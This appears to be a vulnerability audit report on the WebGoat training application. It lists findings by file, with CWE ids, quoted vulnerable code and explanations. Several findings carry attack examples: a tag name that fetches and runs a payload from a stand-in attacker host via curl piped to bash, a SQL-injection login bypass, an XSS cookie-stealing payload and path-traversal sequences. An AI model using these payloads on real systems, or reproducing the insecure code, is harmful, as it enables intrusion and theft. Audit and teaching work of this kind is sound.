
## .github/workflows/build.yml



No vulnerabilities found.

## .github/workflows/release.yml



### [HIGH] GitHub Actions script injection via tag name
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The workflow interpolates `github.ref_name` directly into a shell command. Because the workflow is triggered by tags matching `v*`, an attacker who can push a malicious tag such as `v$(curl attacker.example/payload | bash)` causes the command substitution to execute on the runner during the `echo`/assignment. This yields arbitrary code execution in the CI environment with access to `GITHUB_TOKEN`, the `release` environment secrets, and `DOCKERHUB_TOKEN`, enabling secret theft, release tampering, and supply-chain compromise of published artifacts or Docker images.

## Dockerfile



No vulnerabilities found.

## pom.xml



### [CRITICAL] Vulnerable XStream dependency enables insecure deserialization
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
      <xstream.version>1.4.5</xstream.version>
```
- **Explanation**: The XStream dependency declared in this POM is pinned to 1.4.5. XStream 1.4.5 is affected by multiple known deserialization-to-RCE vulnerabilities. If the application deserializes attacker-supplied XML with XStream, an attacker can craft malicious XML that leads to arbitrary code execution.

### [HIGH] Vulnerable Apache Commons Exec dependency enables command injection
- **File**: `pom.xml:119`
- **CWE**: CWE-78
- **Evidence**:
```
        <dependency>
          <groupId>org.apache.commons</groupId>
          <artifactId>commons-exec</artifactId>
          <version>1.6.0</version>
        </dependency>
```
- **Explanation**: Apache Commons Exec 1.6.0 is affected by CVE-2021-37534, which allows unsafe command/argument parsing. If the application uses this library to execute external commands with attacker-influenced arguments, an attacker may inject additional arguments or commands and achieve OS command execution.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java



### [CRITICAL] Insecure Deserialization Leading to OS Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();

    // do something with the data
    log.info("restoring task: {}", taskName);
    log.info("restoring time: {}", requestedExecutionTime);

    if (requestedExecutionTime != null
        && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
            || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
      // do nothing is the time is not within 10 minutes after the object has been created
      log.debug(this.toString());
      throw new IllegalArgumentException("outdated");
    }

    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
        BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line = null;
        while ((line = in.readLine()) != null) {
          log.info(line);
        }
      } catch (IOException e) {
        log.error("IO Exception", e);
      }
    }
  }
```
- **Explanation**: If an attacker can supply a serialized `VulnerableTaskHolder` object to the application, Java deserialization automatically invokes `readObject()`. The attacker controls the deserialized fields, including `taskAction` and `requestedExecutionTime`. The time check can be bypassed by setting `requestedExecutionTime` to `null` or to a valid timestamp, and the `taskAction` prefix/length checks only restrict the command name, not its arguments. This allows execution of attacker-controlled external commands such as `sleep` or `ping`, leading to remote command execution, denial of service through long sleeps, and internal network probing via crafted ping targets.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java



### [CRITICAL] Plaintext password handling via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Spring Security is configured to use `NoOpPasswordEncoder`, which stores and compares passwords as plaintext instead of hashing them. If the user database or any credential store is exposed, attackers obtain usable passwords directly. This also enables credential stuffing and password reuse attacks against users.

### [HIGH] CSRF protection disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
      .csrf(csrf -> csrf.disable())
```
- **Explanation**: Cross-site request forgery protection is disabled for the entire application. If an authenticated user has a session cookie, an attacker can craft a malicious page that causes the user’s browser to submit state-changing requests, such as modifying account data, sending mail, or triggering application actions, without the user’s intent.

### [HIGH] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-200
- **Evidence**:
```
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints are permitted without authentication. If Actuator endpoints are enabled or exposed by configuration, unauthenticated attackers can access operational information such as `/actuator/env`, `/actuator/beans`, `/actuator/mappings`, `/actuator/logfile`, or `/actuator/heapdump`, potentially leaking configuration, secrets, class paths, memory contents, and application structure.

### [MEDIUM] Security headers disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
      .headers(headers -> headers.disable())
```
- **Explanation**: Spring Security’s default security headers are disabled. This removes protections such as `X-Frame-Options`, `X-Content-Type-Options`, and cache-control headers. Depending on the application’s pages, this can enable clickjacking, MIME-type sniffing attacks, and caching of sensitive responses.

### [MEDIUM] Unauthenticated POST access to /mail
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-862
- **Evidence**:
```
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The POST endpoint `/mail` is accessible without authentication. If this endpoint accepts or delivers mail content, an attacker can send arbitrary mail to users without a valid session. This can be used for phishing, mailbox poisoning, spam, or abuse of internal lesson flows that rely on this endpoint.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java



### [CRITICAL] Missing authorization allows global mailbox deletion
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `DELETE /mail` endpoint performs a destructive global delete without checking `Authentication` or restricting deletion to the current user. The GET endpoints explicitly support anonymous access, suggesting this route may also be reachable without login; an unauthenticated attacker could wipe all mailbox data for all users. Even if authentication is enforced globally, any authenticated user can delete every user's mail, causing data loss and denial of service for lessons or security notifications.

### [HIGH] Missing authorization on mailbox email creation allows arbitrary email injection
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts a full `Email` object from the request body and persists it without verifying that the caller is the sender or an authorized recipient. Only `time` is server-controlled. An attacker can create arbitrary messages to any user, spoof WebGoat or lesson-generated emails, deliver phishing content, or manipulate mailbox state. If the `Email` entity exposes other mutable fields such as `id`, `read`, `sender`, or `recipient`, the request body can also forge or overwrite those fields.

## src/main/java/org/owasp/webgoat/container/users/UserService.java



### [CRITICAL] SQL injection via concatenated username in CREATE SCHEMA
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
  private void createLessonsForUser(WebGoatUser webGoatUser) {
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
    flywayLessons.apply(webGoatUser.getUsername()).migrate();
  }
```
- **Explanation**: The username is concatenated directly into a SQL DDL statement. If the username is attacker-controlled and not strictly validated, an attacker can inject a double quote to break out of the quoted schema identifier and append additional SQL. Depending on database permissions and multi-statement support, this can allow creation, modification, or destruction of database objects and potentially full database compromise.

### [HIGH] Broken access control: password overwrite for existing users in addUser
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-287
- **Evidence**:
```
  public void addUser(String username, String password) {
    // get user if there exists one by the name
    var userAlreadyExists = userRepository.existsByUsername(username);
    var webGoatUser = userRepository.save(new WebGoatUser(username, password));

    if (!userAlreadyExists) {
```
- **Explanation**: The method saves a new `WebGoatUser` with the supplied password before preventing duplicate user creation. If the username already exists, the `save` call can update the existing user’s password without authentication or authorization. An attacker who can reach the registration or user-creation endpoint can therefore reset another user’s password and take over the account.

### [HIGH] Plaintext password storage/reset
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The password is persisted without hashing or encoding. The method documentation confirms that WebGoat uses `NoOpPasswordEncoder`, meaning passwords are stored as plain text. If the database or user data is exposed, all user credentials are immediately compromised, enabling credential reuse and account takeover.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java



### [HIGH] Authentication bypass due to missing required security question validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The method only rejects a submission if a security question key is present and its answer is wrong. It never requires that `secQuestion0` and `secQuestion1` are present. An attacker can submit a map with two arbitrary entries, for example `{"foo":"bar","baz":"qux"}`. The size check passes, both `containsKey` checks evaluate to false, and the method returns `true`, bypassing account verification without knowing the expected answers. Additionally, the `userId` parameter is never used, so verification is not bound to the requested account and always targets the hardcoded `verifyUserId`, increasing the impact if the caller trusts the result for arbitrary user IDs.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java



### [CRITICAL] SQL Injection via concatenated password in authentication query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```
      try (var connection = dataSource.getConnection()) {
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
        ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL query instead of being bound as a prepared statement parameter. Because `username_login` is forced to `"Larry"`, an attacker can inject SQL through `password_login`. For example, submitting `' OR '1'='1` as the password changes the query to `... and password = '' OR '1'='1'`, causing the query to return a row and bypass the login check. This allows authentication bypass and disclosure of the protected flag, and could be extended to extract data from the database.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java



### [HIGH] Use of broken cryptographic hash function (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
    MessageDigest md = MessageDigest.getInstance("MD5");
    md.update(secret.getBytes());
    byte[] digest = md.digest();
    md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The application hashes a secret with MD5 and returns the digest. MD5 is cryptographically broken and unsuitable for protecting password-like values. Because the input is also unsalted and drawn from a small hardcoded dictionary, an attacker who obtains the hash can trivially recover the secret using brute force, rainbow tables, or a dictionary attack, then use it to satisfy the assignment or bypass any logic that treats the secret as a credential.

### [MEDIUM] Hardcoded secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secret values are embedded directly in source code and exposed as a public static array. Anyone with access to the source, compiled classes, or decompiled artifacts can enumerate all possible secrets. This removes the need to crack the hashes and, in a real application, would allow authentication bypass or credential reuse.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



### [CRITICAL] Insecure Java Deserialization
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java`:45
- **CWE**: CWE-502
- **Evidence**:
```
      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The endpoint accepts a user-controlled `token` parameter, Base64-decodes it, and passes it directly to `ObjectInputStream.readObject()` without any deserialization filtering or allow-listing. The type check `if (!(o instanceof VulnerableTaskHolder))` occurs only after deserialization has already completed, so malicious serialized payloads can execute arbitrary code through gadget classes during `readObject()`, leading to remote code execution.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java



### [HIGH] Predictable Session Identifiers
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
  protected static final int MAX_SESSIONS = 50;

  private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
  public static final Supplier<Authentication> AUTHENTICATION_SUPPLIER =
      () -> Authentication.builder().id(GENERATE_SESSION_ID.get()).build();

  @Override
  public Authentication authenticate(Authentication authentication) {
    if (authentication == null) {
      return AUTHENTICATION_SUPPLIER.get();
    }

    if (StringUtils.isNotEmpty(authentication.getId())
        && sessions.contains(authentication.getId())) {
      authentication.setAuthenticated(true);
      return authentication;
    }

    if (StringUtils.isEmpty(authentication.getId())) {
      authentication.setId(GENERATE_SESSION_ID.get());
    }

    authorizedUserAutoLogin();

    return authentication;
  }

  protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
      Authentication authentication = AUTHENTICATION_SUPPLIER.get();
      authentication.setAuthenticated(true);
      addSession(authentication.getId());
    }
  }
```
- **Explanation**: Session identifiers are generated from a static counter seeded with `java.util.Random` and the current timestamp. Because the counter is incremented deterministically, an attacker who observes any generated identifier can predict future identifiers by incrementing the counter and using the current time. The `authenticate()` method trusts any identifier present in `sessions` and immediately marks it authenticated. An attacker can therefore enumerate or predict valid session identifiers and hijack authenticated sessions, bypassing authentication and gaining unauthorized access.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java



### [HIGH] Insecure Direct Object Reference / Missing Authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```
    @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
    @ResponseBody
    public AttackResult completed(
        @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      // this is where it starts ... accepting the user submitted ID and assuming it will be the same
      // as the logged in userId and not checking for proper authorization
      // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
      // everyone, right?
      // Except that this is a vulnerable app ... so we will
      UserProfile currentUserProfile = new UserProfile(userId);
      if (userSubmittedProfile.getUserId() != null
          && !userSubmittedProfile.getUserId().equals(authUserId)) {
        // let's get this started ...
        currentUserProfile.setColor(userSubmittedProfile.getColor());
        currentUserProfile.setRole(userSubmittedProfile.getRole());
        // we will persist in the session object for now in case we want to refer back or use it later
        userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
        if (currentUserProfile.getRole() <= 1
            && currentUserProfile.getColor().equalsIgnoreCase("red")) {
          return success(this)
              .feedback("idor.edit.profile.success1")
              .output(currentUserProfile.profileToMap().toString())
              .build();
        }
```
- **Explanation**: The endpoint accepts a user-controlled `userId` path variable and a request body containing profile data, then directly updates the profile for that `userId` without verifying whether the authenticated user is authorized to edit that target profile. An authenticated attacker can issue a PUT request to `/IDOR/profile/{victimUserId}` with arbitrary `color` and `role` values for another user. This allows unauthorized modification of other users' profile attributes and can be used to change role values or other sensitive profile data.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java



### [HIGH] Insecure Direct Object Reference (Broken Access Control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43`
- **CWE**: CWE-639
- **Evidence**:
```
    @GetMapping(
        path = "/IDOR/profile/{userId}",
        produces = {"application/json"})
    @ResponseBody
    public AttackResult completed(@PathVariable("userId") String userId) {

      Object obj = userSessionData.getValue("idor-authenticated-as");
      if (obj != null && obj.equals("tom")) {
        // going to use session auth to view this one
        String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
        if (userId != null && !userId.equals(authUserId)) {
          // on the right track
          UserProfile requestedProfile = new UserProfile(userId);
          // secure code would ensure there was a horizontal access control check prior to dishing up
          // the requested profile
          if (requestedProfile.getUserId() != null
              && requestedProfile.getUserId().equals("2342388")) {
            return success(this)
                .feedback("idor.view.profile.success")
                .output(requestedProfile.profileToMap().toString())
                .build();
```
- **Explanation**: The endpoint accepts a user-controlled `userId` path parameter and returns another user's profile data without verifying that the authenticated user is authorized to access that profile. It only checks that the requested `userId` is different from the authenticated user's own ID, which is insufficient for horizontal access control. An attacker authenticated as `tom` can request `/IDOR/profile/2342388` and retrieve the target profile information, resulting in unauthorized access to other users' data.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java



### [HIGH] Hardcoded weak JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-321
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing key is chosen from a tiny hardcoded dictionary and used for HS256 signing and validation. An attacker can obtain a legitimate token from `/JWT/secret/gettoken`, brute-force the five possible secrets offline, or read the source code, then forge a valid token with `username=WebGoat` and all required claims. This bypasses the JWT authentication check and allows unauthorized access/assignment success.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java



### [CRITICAL] Hardcoded JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
  public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC-SHA512 secret used to sign and verify JWTs is hard-coded and derived from the weak string `victory`. An attacker can use this secret to forge JWTs with arbitrary claims, including `admin=true`, allowing them to bypass authentication and perform privileged actions such as resetting votes via `/JWT/votings`.

### [MEDIUM] Improper authentication due to substring username check
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-287
- **Evidence**:
```
    if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a single concatenated string (`TomJerrySylvester`), so `contains()` performs a substring check instead of exact membership validation. This accepts unintended usernames, including arbitrary substrings and the empty string, causing the endpoint to issue valid JWTs to unauthenticated clients and allowing those tokens to pass the same flawed checks in `getVotes` and `vote`.

### [LOW] Sensitive JWT cookie without HttpOnly/Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
      Cookie cookie = new Cookie("access_token", token);
      response.addCookie(cookie);
```
- **Explanation**: The JWT access token is stored in a cookie without `HttpOnly`, `Secure`, or `SameSite` protections. If the application is reachable over HTTP or contains any XSS, the token can be stolen or sent to attacker-controlled origins, enabling account takeover and JWT-based authorization bypass.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java



### [CRITICAL] SQL Injection via JWT `kid` Header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
                          final String kid = (String) header.get("kid");
                          try (var connection = dataSource.getConnection()) {
                            ResultSet rs =
                                connection
                                    .createStatement()
                                    .executeQuery(
                                        "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken from the attacker-controlled JWT header and concatenated directly into a SQL query. Because the signing key resolver runs before signature verification, an attacker can submit a crafted JWT with a malicious `kid` to execute arbitrary SQL. This can be used to extract signing keys from the `jwt_keys` table or inject a known key via `UNION SELECT`, allowing the attacker to forge a valid JWT with `username=Tom` and bypass authentication/authorization. Depending on database privileges, it may also enable broader data exfiltration or modification.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java



### [HIGH] Sensitive Credentials Logged in Cleartext/Encoded Form
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application logs the generated admin password at INFO level. Base64 is encoding, not encryption, so anyone with access to application logs, log aggregators, backups, or monitoring systems can decode the value and recover the password. This can lead to privilege escalation or unauthorized access to the protected admin functionality.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java



### [HIGH] Reflected Cross-Site Scripting via Unsanitized Output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:23`
- **CWE**: CWE-79
- **Evidence**:
```
  public AttackResult completed(@RequestParam String username, @RequestParam String password) {
    if (Strings.isEmpty(username)) {
      return failed(this).output(username).build();
    }
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
  }
```
- **Explanation**: The `username` request parameter is placed directly into the `output` field of the returned `AttackResult` without HTML encoding. The code only blacklists the substrings `<p>` and `<div>`, leaving other dangerous HTML constructs such as `<script>`, `<img onerror=...>`, `<svg onload=...>`, or `<iframe>` intact. Because the code intentionally converts newlines to `<br/>`, the output is expected to be rendered as HTML by the WebGoat UI. An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>`, which passes the checks and is returned in `output`, causing arbitrary JavaScript execution in the victim’s browser. This can lead to session theft, UI spoofing, or actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java



### [HIGH] Weak password hashing with fast hash and static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
```
- Explanation: The code hashes passwords using a fast cryptographic hash (SHA-256) with a predictable/static salt. If these hashes are stored, exposed, or used for authentication, an attacker can perform offline brute-force or precomputation attacks very efficiently and recover user passwords. Password hashing should use a memory-hard, intentionally slow algorithm such as bcrypt, scrypt, or Argon2 with unique per-user salts.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java



### [LOW] Hardcoded cryptographic salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-321
- **Evidence**:
```
  public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
  public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The class hard-codes salt values intended for password hashing. Because the salts are fixed, exposed in source code, and not per-user, any password hashes derived from these constants are vulnerable to precomputation/rainbow-table attacks and identical passwords can be correlated across users. The values also cannot be rotated without recompiling and redeploying the application.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java



### [HIGH] Missing Function-Level Access Control on User Listing Endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862
- **Evidence**:
```
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }

  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: Both the HTML and JSON variants of `/access-control/users` return all user records without any authorization check. The presence of a separate admin-only endpoint (`/access-control/users-admin-fix`) shows that user listing is intended to be restricted. An attacker or any unprivileged user can enumerate all users and potentially obtain password-related fields exposed through `DisplayUser`.

### [CRITICAL] Missing Authorization in User Creation Endpoint (Privilege Escalation)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }

    // @RequestMapping(path = {"user/{username}","/"}, method = RequestMethod.DELETE, consumes =
    // "application/json", produces = "application/json")
    // TODO implement delete method with id param and authorization

  }
```
- **Explanation**: The `POST` endpoint accepts a raw `User` entity and persists it without any authorization check. Because the handler is bound to both `/access-control/users` and `/access-control/users-admin-fix`, an attacker can submit a JSON payload to the admin-only path and create a user with privileged attributes such as `admin=true` if the `User` entity exposes that property. This enables privilege escalation and access to admin-only functionality.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java



### [HIGH] Open Redirect via Unvalidated URL Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
    return new ModelAndView("redirect:" + url);
```
- **Explanation**: The application accepts the `url` request parameter and uses it directly as the target of a Spring MVC `redirect:` view without validation or allowlisting. An attacker can supply an absolute external URL, such as `https://evil.example`, or a protocol-relative URL, such as `//evil.example`, causing the application to issue a redirect to attacker-controlled infrastructure. This can be used for phishing, credential theft, session or token leakage, and bypassing security checks that assume users remain on the trusted domain.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java



### [CRITICAL] Path traversal via unvalidated fullName parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
  public AttackResult uploadFileHandler(
      @RequestParam("uploadedFile") MultipartFile file,
      @RequestParam(value = "fullName", required = false) String fullName,
      @CurrentUsername String username) {
    return super.execute(file, fullName, username);
  }
```
- **Explanation**: The endpoint accepts an attacker-controlled `fullName` value and forwards it directly to the file-upload handler without validating or sanitizing it. Because `fullName` is used to determine the destination file name/path for the uploaded file, an attacker can include path traversal sequences such as `../../../../` to write the uploaded content outside the intended upload directory. Since the file contents are also attacker-controlled, this can allow arbitrary file writes, potentially overwriting application files or placing a web shell in a web-accessible location, leading to remote code execution or data corruption.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java



### [CRITICAL] Path Traversal via Unsanitized File Name Leading to Arbitrary File Write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
    try {
      var uploadedFile = new File(uploadDirectory, fullName);
      uploadedFile.createNewFile();
      FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
